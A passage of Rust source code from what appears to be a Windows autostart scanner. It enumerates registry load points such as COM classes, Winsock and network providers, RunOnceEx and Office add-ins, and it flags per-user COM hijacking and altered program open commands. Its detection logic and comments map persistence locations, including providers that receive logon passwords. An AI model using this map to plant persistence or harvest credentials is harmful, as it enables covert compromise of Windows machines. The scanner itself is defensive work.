    }

    fn describe_class(&mut self, it: &mut SysItem, clsid: &str, view: View, user: bool) {
        if clsid.is_empty() {
            return;
        }
        it.set("CLSID", clsid);
        if let Some(c) = self.class(clsid, view, user) {
            it.set("Name", c.name);
            it.set("File", c.file);
        }
    }

    /// What a COM class loads, looked up once per scan (None when it is not registered).
    fn class(&mut self, clsid: &str, view: View, user: bool) -> Option<Com> {
        let id = (clsid.to_ascii_uppercase(), view, user);
        if let Some(c) = self.classes.get(&id) {
            return c.clone();
        }
        let keys = self.class_keys(clsid, view, user);
        let c = (!keys.is_empty()).then(|| {
            let name = keys.iter().find_map(|k| string(k, "").filter(|s| !s.trim().is_empty())).map(|s| display_text(&s));
            Com { name: name.unwrap_or_default(), file: server_file(&keys, view).unwrap_or_default() }
        });
        self.classes.insert(id, c.clone());
        c
    }

    fn shell_extensions(&mut self) {
        for root in [HKLM_CLASSES, HKCU_CLASSES] {
            let Some(rk) = RegKey::open_path(root) else { continue };
            for ty in SHELL_TYPES {
                for &(handlers, kind) in SHELL_HANDLERS {
                    let sub = format!(r"{}\shellex\{}", ty, handlers);
                    if let Some(k) = rk.open_sub(&sub) {
                        self.com_subkeys_of(&k, kind, &format!(r"{}\{}", root, sub), Native, true);
                    }
                }
            }
        }
    }

    /// The COM classes of the user, and the classes of Windows they take the place of (COM
    /// hijacking): Windows looks for a class in the user's registry first.
    fn user_classes(&mut self) {
        let mut found = Vec::new();
        for view in [Native, Wow] {
            let (Some(k), machine) = self.clsid_roots(view) else { continue };
            let user = format!(r"{}\{}", HKCU_CLASSES, clsid_folder(view));
            for sub in k.subkeys() {
                let Some(ck) = k.open_sub(&sub) else { continue };
                let servers: Vec<(&str, String)> = ["InprocServer32", "LocalServer32"]
                    .into_iter()
                    .filter_map(|s| ck.open_sub(s).map(|sk| (s, string(&sk, "").unwrap_or_default())))
                    .collect();
                let treat_as = ck.open_sub("TreatAs").and_then(|t| string(&t, ""));
                if servers.is_empty() && treat_as.is_none() {
                    continue;
                }
                let mut it = entry(format!(r"{}\{}", user, sub), USER_COM, view);
                if let Some(n) = string(&ck, "") {
                    it.set("Name", display_text(&n));
                }
                for (server, raw) in servers {
                    it.set(server, if raw.trim().is_empty() { "(empty)" } else { raw.as_str() });
                }
                if let Some(t) = treat_as {
                    it.set("TreatAs", t);
                }
                it.set("File", server_file(std::slice::from_ref(&ck), view).unwrap_or_default());
                // The class of the machine that this one takes the place of
                if let Some(mk) = machine.and_then(|m| m.open_sub(&sub)) {
                    it.set("Overrides", server_file(std::slice::from_ref(&mk), view).unwrap_or_default());
                }
                found.push(it);
            }
        }
        self.items.extend(found);
    }

    fn winsock(&mut self) {
        for &(path, view) in WINSOCK_PROTOCOLS {
            let Some(k) = RegKey::open_path(path) else { continue };
            let mut names: HashSet<String> = HashSet::new();
            for sub in k.subkeys() {
                let Some((_, data)) = k.open_sub(&sub).and_then(|sk| sk.raw("PackedCatalogItem")) else { continue };
                let Some(p) = parse_packed_catalog_item(&data) else { continue };
                // Names are unique in practice; an entry with the name of another one gets its id
                let mut name = if p.name.trim().is_empty() { format!("({})", p.entry_id) } else { p.name.clone() };
                if !names.insert(name.to_uppercase()) {
                    name = format!("{} ({})", name, p.entry_id);
                }
                let mut it = entry(value_key(path, &name), WINSOCK_PROVIDER, view);
                it.set("File", module_path(&p.dll, view, ".dll"));
                if p.name.starts_with('@') {
                    it.set("Name", display_text(&p.name));
                }
                it.set("Type", p.kind);
                it.set("Provider ID", p.provider);
                self.items.push(it);
            }
        }
        for &(path, view) in WINSOCK_NAMESPACES {
            let Some(k) = RegKey::open_path(path) else { continue };
            for sub in k.subkeys() {
                let Some(sk) = k.open_sub(&sub) else { continue };
                let id = sk.raw("ProviderId").and_then(|(_, d)| guid_text(&d)).unwrap_or_else(|| sub.clone());
                let mut it = entry(value_key(path, &id), WINSOCK_NAMESPACE, view);
                it.set("File", module_path(&string(&sk, "LibraryPath").unwrap_or_default(), view, ".dll"));
                if let Some(n) = string(&sk, "DisplayString") {
                    it.set("Name", display_text(&n));
                }
                if sk.dword("Enabled") == Some(0) {
                    it.set("Enabled", "no");
                }
                self.items.push(it);
            }
        }
    }

    fn modules(&mut self) {
        for &(kind, path, view) in MODULE_VALUES {
            let Some(k) = RegKey::open_path(path) else { continue };
            for (name, t, d) in k.values() {
                // KnownDLLs: DllDirectory and DllDirectory32 name folders
                if (t != REG_SZ && t != REG_EXPAND_SZ) || name.to_ascii_lowercase().starts_with("dlldirectory") {
                    continue;
                }
                let module = utf16_bytes(&d);
                if module.trim().is_empty() {
                    continue;
                }
                let mut it = entry(value_key(path, &name), kind, view);
                it.set("File", module_path(&module, view, ".dll"));
                self.items.push(it);
            }
        }
        for &(path, view) in ERROR_MODULES {
            let Some(k) = RegKey::open_path(path) else { continue };
            for (name, _, _) in k.values() {
                if name.trim().is_empty() {
                    continue;
                }
                let mut it = entry(value_key(path, &name), ERROR_MODULE, view);
                it.set("File", module_path(&name, view, ".dll"));
                self.items.push(it);
            }
        }
        for &(kind, path, value) in MODULE_SUBKEYS {
            let Some(k) = RegKey::open_path(path) else { continue };
            for sub in k.subkeys() {
                let Some(sk) = k.open_sub(&sub) else { continue };
                let mut it = entry(format!(r"{}\{}", path, sub), kind, Native);
                it.set("File", module_path(&string(&sk, value).unwrap_or_default(), Native, ".dll"));
                if let Some(n) = string(&sk, "") {
                    it.set("Name", display_text(&n));
                }
                if kind == TIME_PROVIDER {
                    if let Some(e) = sk.dword("Enabled") {
                        it.set("Enabled", if e == 0 { "no" } else { "yes" });
                    }
                }
                self.items.push(it);
            }
        }
    }

    /// Print processors, in the folder of their environment (spool\prtprocs\x64).
    fn print_processors(&mut self) {
        let Some(k) = RegKey::open_path(PRINT_ENVIRONMENTS) else { return };
        for env in k.subkeys() {
            let Some(ek) = k.open_sub(&env) else { continue };
            let Some(pk) = ek.open_sub("Print Processors") else { continue };
            let folder = format!(r"{}\spool\prtprocs\{}", dirs().system, string(&ek, "Directory").unwrap_or_default().trim());
            for name in pk.subkeys() {
                let Some(sk) = pk.open_sub(&name) else { continue };
                let driver = string(&sk, "Driver").unwrap_or_default();
                let driver = driver.trim();
                let file = if !driver.is_empty() && !driver.contains(['\\', '/', '%']) {
                    path_combine(&folder, driver)
                } else {
                    module_path(driver, Native, ".dll")
                };
                let mut it = entry(format!(r"{}\{}\Print Processors\{}", PRINT_ENVIRONMENTS, env, name), PRINT_PROCESSOR, Native);
                it.set("File", file);
                self.items.push(it);
            }
        }
    }

    /// The DLL of each network provider (they get the password of the user at each logon).
    fn network_providers(&mut self) {
        let Some(order) = RegKey::open_path(PROVIDER_ORDER) else { return };
        for name in list(&order, "ProviderOrder") {
            let key = format!(r"HKLM\SYSTEM\CurrentControlSet\Services\{}\NetworkProvider", name);
            let Some(k) = RegKey::open_path(&key) else { continue };
            let Some(path) = string(&k, "ProviderPath") else { continue };
            let mut it = entry(value_key(&key, "ProviderPath"), NETWORK_PROVIDER, Native);
            it.set("File", module_path(&path, Native, ".dll"));
            if let Some(n) = string(&k, "Name") {
                it.set("Name", display_text(&n));
            }
            self.items.push(it);
        }
    }

    /// Entries of list values, one entry each ("key > value > entry").
    fn lists(&mut self) {
        for &(kind, path, value) in LSA_LISTS {
            let Some(k) = RegKey::open_path(path) else { continue };
            for e in list(&k, value) {
                // An empty list is stored as ""
                let e = e.trim_matches('"').trim();
                if e.is_empty() {
                    continue;
                }
                let mut it = entry(list_key(path, value, e), kind, Native);
                it.set("File", module_path(e, Native, ".dll"));
                self.items.push(it);
            }
        }
        if let Some(k) = RegKey::open_path(SESSION_MANAGER) {
            for value in SESSION_MANAGER_LISTS {
                for e in list(&k, value) {
                    // "autocheck autochk *": autocheck says what follows is a native program
                    let args = arguments(&e);
                    let program = match args.first().copied() {
                        Some(a) if a.eq_ignore_ascii_case("autocheck") => args.get(1).copied().unwrap_or_default(),
                        Some(a) => a,
                        None => "",
                    };
                    let mut it = entry(list_key(SESSION_MANAGER, value, &e), BOOT_PROGRAM, Native);
                    it.set("File", program_path(program, Native));
                    it.set("Command", e.as_str());
                    self.items.push(it);
                }
            }
        }
        if let Some(k) = RegKey::open_path(RDPWD) {
            for e in list(&k, "StartupPrograms") {
                let mut it = entry(list_key(RDPWD, "StartupPrograms", &e), RDP_PROGRAM, Native);
                it.set("File", command_file(&e, Native));
                it.set("Command", e.as_str());
                self.items.push(it);
            }
        }
    }

    /// Values that hold a command line or the path of a module.
    fn commands(&mut self) {
        for &(kind, path, value, view) in COMMAND_VALUES {
            let Some(k) = RegKey::open_path(path) else { continue };
            self.command(&k, kind, path, value, view);
        }
        for &(kind, path, value, ext) in PATH_VALUES {
            let Some(v) = RegKey::open_path(path).and_then(|k| string(&k, value)).filter(|v| !v.trim().is_empty()) else {
                continue;
            };
            let mut it = entry(value_key(path, value), kind, Native);
            it.set("File", module_path(&v, Native, ext));
            it.set("Value", v);
            self.items.push(it);
        }
        // The program each kind of Remote Desktop connection starts in place of the desktop
        if let Some(k) = RegKey::open_path(WINSTATIONS) {
            for sub in k.subkeys() {
                let Some(sk) = k.open_sub(&sub) else { continue };
                self.command(&sk, RDP_PROGRAM, &format!(r"{}\{}", WINSTATIONS, sub), "InitialProgram", Native);
            }
        }
        for path in INSTALL_MODE_RUN_KEYS {
            let Some(k) = RegKey::open_path(path) else { continue };
            for (name, _, _) in k.values() {
                self.command(&k, INSTALL_MODE_RUN, path, &name, Native);
            }
        }
        // RunOnceEx: "DLL|function|arguments" or a command, in numbered sections
        for &(path, view) in RUN_ONCE_EX_KEYS {
            let Some(k) = RegKey::open_path(path) else { continue };
            for sub in k.subkeys() {
                let Some(sk) = k.open_sub(&sub) else { continue };
                for (name, t, d) in sk.values() {
                    if name.is_empty() || (t != REG_SZ && t != REG_EXPAND_SZ) {
                        continue;
                    }
                    let cmd = utf16_bytes(&d);
                    let file = match cmd.split('|').find(|s| !s.trim().is_empty()) {
                        Some(dll) if cmd.contains('|') => module_path(dll, view, ".dll"),
                        _ => command_file(&cmd, view),
                    };
                    let mut it = entry(value_key(&format!(r"{}\{}", path, sub), &name), RUN_ONCE_EX, view);
                    it.set("File", file);
                    it.set("Command", cmd);
                    self.items.push(it);
                }
            }
        }
    }

    /// An entry for a value of `k` (at `path`) that holds a command line, when it is set.
    fn command(&mut self, k: &RegKey, kind: &str, path: &str, value: &str, view: View) {
        let Some(cmd) = string(k, value).filter(|c| !c.trim().is_empty()) else { return };
        let mut it = entry(value_key(path, value), kind, view);
        it.set("File", command_file(&cmd, view));
        it.set("Command", cmd);
        self.items.push(it);
    }

    fn office(&mut self) {
        for &(root, view) in OFFICE_ROOTS {
            let Some(rk) = RegKey::open_path(root) else { continue };
            for app in OFFICE_APPS {
                let addins = format!(r"{}\Addins", app);
                let Some(ak) = rk.open_sub(&addins) else { continue };
                for progid in ak.subkeys() {
                    let Some(sk) = ak.open_sub(&progid) else { continue };
                    let mut it = entry(format!(r"{}\{}\{}", root, addins, progid), OFFICE_ADDIN, view);
                    if let Some(n) = string(&sk, "FriendlyName") {
                        it.set("Name", display_text(&n));
                    }
                    if let Some(b) = sk.dword("LoadBehavior") {
                        it.set("Load behavior", load_behavior(b));
                    }
                    // VSTO add-ins: a manifest that VSTOLoader.dll reads, not a module
                    if let Some(m) = string(&sk, "Manifest") {
                        it.set("Manifest", m.split('|').next().unwrap_or_default());
                    }
                    if let Some(clsid) = progid_class(&progid) {
                        // The keys of the user serve 64-bit and 32-bit Office alike
                        let c = self.class(&clsid, view, true).or_else(|| if view == Native { self.class(&clsid, Wow, true) } else { None });
                        it.set("CLSID", clsid);
                        if let Some(c) = c {
                            it.set("File", c.file);
                        }
                    }
                    self.items.push(it);
                }
            }
        }
        for &(path, view) in OFFICE_TEST_KEYS {
            let Some(k) = RegKey::open_path(path) else { continue };
            let mut it = entry(path, OFFICE_TEST, view);
            if let Some(v) = string(&k, "") {
                it.set("File", module_path(&v, view, ".dll"));
                it.set("Value", v);
            }
            self.items.push(it);
        }
    }

    /// The open command of the file types of programs and scripts, and the file type of the
    /// extensions of programs, machine-wide and for the user (which takes precedence).
    fn file_types(&mut self) {
        for root in [HKLM_CLASSES, HKCU_CLASSES] {
            for class in OPEN_CLASSES {
                let path = format!(r"{}\{}\shell\open\command", root, class);
                let Some(k) = RegKey::open_path(&path) else { continue };
                let cmd = string(&k, "").unwrap_or_default();
                let mut it = entry(path, OPEN_COMMAND, Native);
                it.set("File", command_file(&cmd, Native));
                it.set("Command", cmd);
                self.items.push(it);
            }
            for (ext, _) in ASSOCIATIONS {
                let path = format!(r"{}\{}", root, ext);
                let Some(class) = RegKey::open_path(&path).and_then(|k| string(&k, "")).filter(|c| !c.trim().is_empty()) else {
                    continue;
                };
                let mut it = entry(path, ASSOCIATION, Native);
                it.set("Class", class);
                self.items.push(it);
            }
        }
    }
}

// ---------------------------------------------------------------------------------------------
// COM classes
// ---------------------------------------------------------------------------------------------

/// The module of a class: its InprocServer32 DLL (the assembly of a .NET class), else the
/// program of its LocalServer32. The first key that has the subkey decides, as Windows merges
/// the keys of the user and of the machine one subkey at a time. None without either subkey.
fn server_file(keys: &[RegKey], view: View) -> Option<String> {
    for k in keys {
        let Some(sk) = k.open_sub("InprocServer32") else { continue };
        let file = module_path(&string(&sk, "").unwrap_or_default(), view, ".dll");
        if path_file_name(&file).eq_ignore_ascii_case("mscoree.dll") {
            let code_base = string(&sk, "CodeBase")
                .or_else(|| sk.subkeys().into_iter().find_map(|v| sk.open_sub(&v).and_then(|vk| string(&vk, "CodeBase"))));
            if let Some(cb) = code_base.filter(|c| !c.trim().is_empty()) {
                return Some(module_path(&cb, view, ".dll"));
            }
        }
        return Some(file);
    }
    for k in keys {
        let Some(sk) = k.open_sub("LocalServer32") else { continue };
        let cmd = string(&sk, "").unwrap_or_default();
        return Some(module_path(split_command(&cmd).0, view, ".exe"));
    }
    None
}

/// The CLSID of a ProgID ("Vendor.Addin").
fn progid_class(progid: &str) -> Option<String> {
    [HKCU_CLASSES, HKLM_CLASSES].iter().find_map(|root| {
        RegKey::open_path(&format!(r"{}\{}\CLSID", root, progid))
            .and_then(|k| string(&k, ""))
            .map(|s| s.trim().to_string())
            .filter(|s| is_guid(s))
    })
}

/// A per-user class that takes the place of one of Windows with a module outside the Windows
/// and Program Files folders (where programs without administrator rights put theirs).
/// Classes the user switched off (an empty InprocServer32) load nothing: not flagged.
fn com_hijack(it: &SysItem, file: &str) -> bool {
    let d = dirs();
    let windows = it.get("Overrides").unwrap_or_default();
    !file.is_empty()
        && is_under(windows, &d.windows)
        && !file.eq_ignore_ascii_case(windows)
        && !is_under(file, &d.windows)
        && !d.program_files.iter().any(|p| is_under(file, p))
}

/// The commands Windows sets for the file types of programs and scripts. Some(None) for these,
/// Some(reason) for another command; None for a text file opened by another editor than
/// Notepad (the usual checks of commands judge it).
fn open_command_reason(it: &SysItem) -> Option<Option<&'static str>> {
    // "<root>\<class>\shell\open\command"
    let class = it.key.rsplit('\\').nth(3).unwrap_or_default().to_ascii_lowercase();
    let cmd = it.get("Command").unwrap_or_default();
    let normal = |s: &str| s.split_whitespace().collect::<Vec<_>>().join(" ").to_ascii_lowercase();
    let (program, args) = split_command(cmd);
    let args = normal(args);
    let file = it.get("File").unwrap_or_default();
    let windows_program = |name: &str| path_file_name(program).eq_ignore_ascii_case(name) && is_under(file, &dirs().windows);
    let windows = match class.as_str() {
        "exefile" | "batfile" | "cmdfile" | "comfile" | "piffile" => normal(cmd) == r#""%1" %*"#,
        "scrfile" => normal(cmd) == r#""%1" /s"#,
        "htafile" => windows_program("mshta.exe") && args.starts_with(r#""%1""#),
        "vbsfile" | "jsfile" => windows_program("wscript.exe") && args == r#""%1" %*"#,
        "regfile" => windows_program("regedit.exe") && args == r#""%1""#,
        "txtfile" if windows_program("notepad.exe") => true,
        _ => return None,
    };
    Some((!windows).then_some(HIJACKED_COMMAND))
}

// ---------------------------------------------------------------------------------------------
// Paths and commands
// ---------------------------------------------------------------------------------------------

struct Dirs {
    /// "C:\Windows"
    windows: String,
    /// "C:\Windows\System32"
    system: String,
    /// "C:\Windows\SysWOW64"
    wow: String,
    /// "C:\Program Files", "C:\Program Files (x86)"
    program_files: Vec<String>,
}

fn dirs() -> &'static Dirs {
    static DIRS: OnceLock<Dirs> = OnceLock::new();
    DIRS.get_or_init(|| {
        let windows = windows_dir().to_string();
        let program_files = ["ProgramFiles", "ProgramFiles(x86)", "ProgramW6432"]
            .iter()
            .filter_map(|v| std::env::var(v).ok())
            .map(|p| p.trim_end_matches('\\').to_string())
            .filter(|p| p.len() > 3)
            .collect();
        Dirs { system: format!(r"{}\System32", windows), wow: format!(r"{}\SysWOW64", windows), windows, program_files }
    })
}

/// Folders of System32 that 32-bit programs see as they are (not redirected to SysWOW64).
const NOT_REDIRECTED: &[&str] = &[r"\catroot", r"\catroot2", r"\driverstore", r"\drivers\etc", r"\logfiles", r"\spool"];

fn starts_with_ci(s: &str, prefix: &str) -> bool {
    s.len() >= prefix.len() && s.as_bytes()[..prefix.len()].eq_ignore_ascii_case(prefix.as_bytes())
}

/// What follows the folder `root` in `path` ("\x.dll", or "" for the folder itself).
fn below<'a>(path: &'a str, root: &str) -> Option<&'a str> {
    let rest = path.get(root.len()..)?;
    (starts_with_ci(path, root) && (rest.is_empty() || rest.starts_with('\\'))).then_some(rest)
}

/// Full path of a module or program named in the registry: quotes removed, variables expanded,
/// a bare name looked up in the system folder, System32 seen as SysWOW64 by 32-bit programs,
/// and `ext` added to a name without extension. Empty when it names no file ("%1").
fn module_path(raw: &str, view: View, ext: &str) -> String {
    let d = dirs();
    let mut s = raw.trim();
    if let Some(r) = s.strip_prefix('"') {
        s = r.split('"').next().unwrap_or_default();
    }
    let mut p = if starts_with_ci(s, "file:///") {
        s[8..].replace("%20", " ")
    } else if starts_with_ci(s, "file://") {
        format!("//{}", s[7..].replace("%20", " "))
    } else {
        expand_env(s)
    }
    .replace('/', "\\");
    if let Some(r) = p.strip_prefix(r"\??\") {
        p = r.to_string();
    }
    if starts_with_ci(&p, r"\SystemRoot\") {
        p = format!("{}{}", d.windows, &p[11..]);
    }
    let p = p.trim();
    if p.is_empty() || p.starts_with('%') {
        return String::new();
    }
    let b = p.as_bytes();
    let absolute = (b.len() > 2 && b[1] == b':' && b[2] == b'\\') || p.starts_with(r"\\");
    let mut p = if absolute {
        p.to_string()
    } else if !p.contains('\\') {
        path_combine(if view == Wow { &d.wow } else { &d.system }, p)
    } else {
        path_combine(&d.windows, p.trim_start_matches('\\'))
    };
    match view {
        Wow => {
            if let Some(rest) = below(&p, &d.system).filter(|r| !NOT_REDIRECTED.iter().any(|n| below(r, n).is_some())) {
                p = format!("{}{}", d.wow, rest);
            }
        }
        Native => {
            if let Some(rest) = below(&p, &format!(r"{}\Sysnative", d.windows)) {
                p = format!("{}{}", d.system, rest);
            }
        }
    }
    if !ext.is_empty() && path_extension(&p).is_empty() {
        p.push_str(ext);
    }
    p
}

/// The program of a command line, as written (without its quotes), and its arguments.
fn split_command(cmd: &str) -> (&str, &str) {
    let cmd = cmd.trim();
    if let Some(r) = cmd.strip_prefix('"') {
        return match r.find('"') {
            Some(e) => (&r[..e], r[e + 1..].trim_start()),
            None => (r, ""),
        };
    }
    // Unquoted, a path with spaces ends with ".exe"
    let lower = cmd.to_ascii_lowercase();
    let mut from = 0;
    while let Some(i) = lower[from..].find(".exe") {
        let end = from + i + 4;
        if lower[end..].is_empty() || lower[end..].starts_with(char::is_whitespace) {
            return (&cmd[..end], cmd[end..].trim_start());
        }
        from = end;
    }
    match cmd.find(char::is_whitespace) {
        Some(i) => (&cmd[..i], cmd[i..].trim_start()),
        None => (cmd, ""),
    }
}

/// The arguments of a command line (quoted ones without their quotes).
fn arguments(args: &str) -> Vec<&str> {
    let mut out = Vec::new();
    let mut rest = args.trim_start();
    while !rest.is_empty() {
        let (token, next) = match rest.strip_prefix('"') {
            Some(r) => r.find('"').map_or((r, ""), |e| (&r[..e], &r[e + 1..])),
            None => rest.find(char::is_whitespace).map_or((rest, ""), |e| (&rest[..e], &rest[e..])),
        };
        out.push(token);
        rest = next.trim_start();
    }
    out
}

/// Full path of the program of a command: like `module_path`, and a bare name missing from
/// the system folder is looked up in the Windows folder (regedit.exe). Empty for a switch
/// ("/UserInstall") or a bare name without extension found in neither ("U"): not a file.
fn program_path(program: &str, view: View) -> String {
    let program = program.trim();
    if program.starts_with(['/', '-']) {
        return String::new();
    }
    let file = module_path(program, view, ".exe");
    if !file.is_empty() && !program.contains(['\\', '/']) && !Path::new(&file).exists() {
        let other = path_combine(&dirs().windows, path_file_name(&file));
        if Path::new(&other).exists() {
            return other;
        }
        if path_extension(program).is_empty() {
            return String::new();
        }
    }
    file
}

/// The file a command line runs: its program, or the DLL it has rundll32 or regsvr32 load.
fn command_file(cmd: &str, view: View) -> String {
    let (program, args) = split_command(cmd);
    let file = program_path(program, view);
    match path_file_name(&file).to_ascii_lowercase().as_str() {
        "rundll32.exe" => {
            let dll = args.split(',').next().unwrap_or_default().trim().trim_matches('"');
            if dll.is_empty() {
                file
            } else {
                module_path(dll, view, ".dll")
            }
        }
        "regsvr32.exe" => match arguments(args).into_iter().rev().find(|a| !a.starts_with(['/', '-'])) {
            Some(dll) => module_path(dll, view, ".dll"),
            None => file,
        },
        _ => file,
    }
}

// ---------------------------------------------------------------------------------------------
// Registry and text helpers
// ---------------------------------------------------------------------------------------------

/// A new entry of these locations.
fn entry(key: impl Into<String>, kind: &str, view: View) -> SysItem {
    let mut it = SysItem::new("startup", key);
    it.set(
        LOCATION,
        match view {
            Native => kind.to_string(),
            Wow => format!("{}{}", kind, BITS_32),
        },
    );
    it
}

/// "key > value" ("(default)" for the unnamed value).
fn value_key(key: &str, value: &str) -> String {
    format!("{}{}{}", key, SEP, if value.is_empty() { "(default)" } else { value })
}

/// "key > value > entry", for an entry of a list value.
fn list_key(key: &str, value: &str, entry: &str) -> String {
    format!("{}{}{}{}{}", key, SEP, value, SEP, entry)
}

/// A string value (REG_SZ or REG_EXPAND_SZ, not expanded).
fn string(k: &RegKey, name: &str) -> Option<String> {
    match k.raw(name)? {
        (REG_SZ | REG_EXPAND_SZ, d) => Some(utf16_bytes(&d)),
        _ => None,
    }
}

/// The entries of a list value: REG_MULTI_SZ, or text separated by commas.
fn list(k: &RegKey, name: &str) -> Vec<String> {
    let entries = match k.raw(name) {
        Some((REG_MULTI_SZ, d)) => utf16_multi(&d),
        Some((REG_SZ | REG_EXPAND_SZ, d)) => utf16_bytes(&d).split(',').map(String::from).collect(),
        _ => Vec::new(),
    };
    entries.into_iter().map(|e| e.trim().to_string()).filter(|e| !e.is_empty()).collect()
}

/// "{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}"
fn is_guid(s: &str) -> bool {
    let b = s.as_bytes();
    b.len() == 38
        && b[0] == b'{'
        && b[37] == b'}'
        && b[1..37].iter().enumerate().all(|(i, &c)| if matches!(i, 8 | 13 | 18 | 23) { c == b'-' } else { c.is_ascii_hexdigit() })
}

/// A GUID stored as 16 bytes, as text.
fn guid_text(b: &[u8]) -> Option<String> {
    let b = b.get(..16)?;
    Some(format!(
        "{{{:08X}-{:04X}-{:04X}-{:02X}{:02X}-{:02X}{:02X}{:02X}{:02X}{:02X}{:02X}}}",
        u32::from_le_bytes([b[0], b[1], b[2], b[3]]),
        u16::from_le_bytes([b[4], b[5]]),
        u16::from_le_bytes([b[6], b[7]]),
        b[8],
        b[9],
        b[10],
        b[11],
        b[12],
        b[13],
        b[14],
        b[15]
    ))
}

/// When Office loads an add-in, from its LoadBehavior.
fn load_behavior(b: u32) -> String {
    let when = if b & 2 != 0 {
        "at startup"
    } else if b & 16 != 0 {
        "the first time, then on demand"
    } else if b & 8 != 0 {
        "on demand"
    } else {
        "not loaded"
    };
    format!("{} ({})", b, when)
}

/// Text in the ANSI code page, up to the first NUL.
fn ansi_z(b: &[u8]) -> String {
    let b = &b[..b.iter().position(|&c| c == 0).unwrap_or(b.len())];
    if b.is_ascii() {
        return String::from_utf8_lossy(b).into_owned();
    }
    unsafe {
        let n = MultiByteToWideChar(0, 0, b.as_ptr(), b.len() as i32, std::ptr::null_mut(), 0);
        if n <= 0 {
            return String::from_utf8_lossy(b).into_owned();
        }
        let mut w = vec![0u16; n as usize];
        let n = MultiByteToWideChar(0, 0, b.as_ptr(), b.len() as i32, w.as_mut_ptr(), n);
        String::from_utf16_lossy(&w[..n.max(0) as usize])
    }
}

/// The text of an indirect string ("@%SystemRoot%\system32\x.dll,-100"), loaded once per run
/// from the resources of its file; other text as it is.
fn display_text(s: &str) -> String {
    let s = s.trim();
    if !s.starts_with('@') {
        return s.to_string();
    }
    static CACHE: OnceLock<Mutex<HashMap<String, String>>> = OnceLock::new();
    let cache = CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Some(v) = cache.lock().ok().and_then(|c| c.get(s).cloned()) {
        return v;
    }
    let src = wide(s);
    let mut buf = vec![0u16; 1024];
    let hr = unsafe { SHLoadIndirectString(src.as_ptr(), buf.as_mut_ptr(), buf.len() as u32, std::ptr::null()) };
    let text = if hr == 0 { from_wide(&buf) } else { String::new() };
    let text = if text.trim().is_empty() { s.to_string() } else { text };
    if let Ok(mut c) = cache.lock() {
        c.insert(s.to_string(), text.clone());
    }
    text
}

/// A Winsock protocol provider, from its PackedCatalogItem value.
#[derive(Debug, PartialEq)]
struct Protocol {
    /// The provider's DLL, as stored ("%SystemRoot%\system32\mswsock.dll").
    dll: String,
    /// szProtocol: a name, or an indirect string.
    name: String,
    provider: String,
    entry_id: u32,
    kind: &'static str,
}

/// Parses a PackedCatalogItem: the path of the provider's DLL in ANSI (MAX_PATH bytes), then a
/// WSAPROTOCOL_INFOW (ProviderId at 20, dwCatalogEntryId at 36, ProtocolChain.ChainLen at 40,
/// szProtocol at 116).
fn parse_packed_catalog_item(b: &[u8]) -> Option<Protocol> {
    const PATH: usize = 260;
    const INFO: usize = 628;
    let info = b.get(PATH..PATH + INFO)?;
    let u32_at = |o: usize| u32::from_le_bytes([info[o], info[o + 1], info[o + 2], info[o + 3]]);
    let name: Vec<u16> = info[116..INFO].as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).take_while(|&c| c != 0).collect();
    Some(Protocol {
        dll: ansi_z(&b[..PATH]),
        name: String::from_utf16_lossy(&name),
        provider: guid_text(&info[20..36])?,
        entry_id: u32_at(36),
        kind: match u32_at(40) {
            0 => "Layered provider",
            1 => "Base provider",
            _ => "Protocol chain",
        },
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::{ChangeKind, ScanProgress};
    use std::collections::BTreeMap;
    use std::time::Instant;

    fn item(key: &str, kind: &str, props: &[(&str, &str)]) -> SysItem {
        let mut it = entry(key, kind, Native);
        for (k, v) in props {
            it.set(k, *v);
        }
        it
    }

    #[test]
    fn packed_catalog_item() {
        let mut b = vec![0u8; 888];
        let dll = br"%SystemRoot%\system32\mswsock.dll";
        b[..dll.len()].copy_from_slice(dll);
        let guid = [0xA0, 0x1A, 0x0F, 0xE7, 0x8B, 0xAB, 0xCF, 0x11, 0x8C, 0xA3, 0x00, 0x80, 0x5F, 0x48, 0xA1, 0x92];
        b[280..296].copy_from_slice(&guid);
        b[296..300].copy_from_slice(&1001u32.to_le_bytes());
        b[300..304].copy_from_slice(&1u32.to_le_bytes());
        for (i, u) in "MSAFD Tcpip [TCP/IP]".encode_utf16().enumerate() {
            b[376 + 2 * i..378 + 2 * i].copy_from_slice(&u.to_le_bytes());
        }
        let p = parse_packed_catalog_item(&b).unwrap();
        assert_eq!(p.dll, r"%SystemRoot%\system32\mswsock.dll");
        assert_eq!(p.name, "MSAFD Tcpip [TCP/IP]");
        assert_eq!(p.provider, "{E70F1AA0-AB8B-11CF-8CA3-00805F48A192}");
        assert_eq!(p.entry_id, 1001);
        assert_eq!(p.kind, "Base provider");
        b[300..304].copy_from_slice(&0u32.to_le_bytes());
        assert_eq!(parse_packed_catalog_item(&b).unwrap().kind, "Layered provider");
        b[300..304].copy_from_slice(&3u32.to_le_bytes());
        assert_eq!(parse_packed_catalog_item(&b).unwrap().kind, "Protocol chain");
        // A path that fills its 260 bytes, longer items and truncated ones
        b[..260].fill(b'a');
        assert_eq!(parse_packed_catalog_item(&b).unwrap().dll.len(), 260);
        b.extend_from_slice(&[0; 16]);
        assert!(parse_packed_catalog_item(&b).is_some());
        assert!(parse_packed_catalog_item(&b[..887]).is_none());
        assert!(parse_packed_catalog_item(&[]).is_none());
    }

    #[test]
    fn module_paths() {
        let d = dirs();
        let sys = |f: &str| format!(r"{}\{}", d.system, f);
        let wow = |f: &str| format!(r"{}\{}", d.wow, f);
        assert_eq!(module_path("mswsock.dll", Native, ".dll"), sys("mswsock.dll"));
        assert_eq!(module_path(" msv1_0 ", Native, ".dll"), sys("msv1_0.dll"));
        assert_eq!(module_path("mswsock.dll", Wow, ".dll"), wow("mswsock.dll"));
        assert_eq!(module_path(r"%SystemRoot%\System32\x.dll", Wow, ".dll"), wow("x.dll"));
        assert_eq!(module_path(r"%SystemRoot%\System32\x.dll", Native, ".dll"), sys("x.dll"));
        assert_eq!(module_path(r"%SystemRoot%\Sysnative\x.dll", Native, ".dll"), sys("x.dll"));
        // Folders 32-bit programs see as they are
        assert_eq!(module_path(r"%SystemRoot%\System32\spool\x.dll", Wow, ".dll"), sys(r"spool\x.dll"));
        assert_eq!(module_path(r"\SystemRoot\System32\a.dll", Native, ""), sys("a.dll"));
        assert_eq!(module_path(r"system32\a.dll", Native, ""), format!(r"{}\system32\a.dll", d.windows));
        assert_eq!(module_path(r#""C:\Program Files\A\a.dll""#, Wow, ".dll"), r"C:\Program Files\A\a.dll");
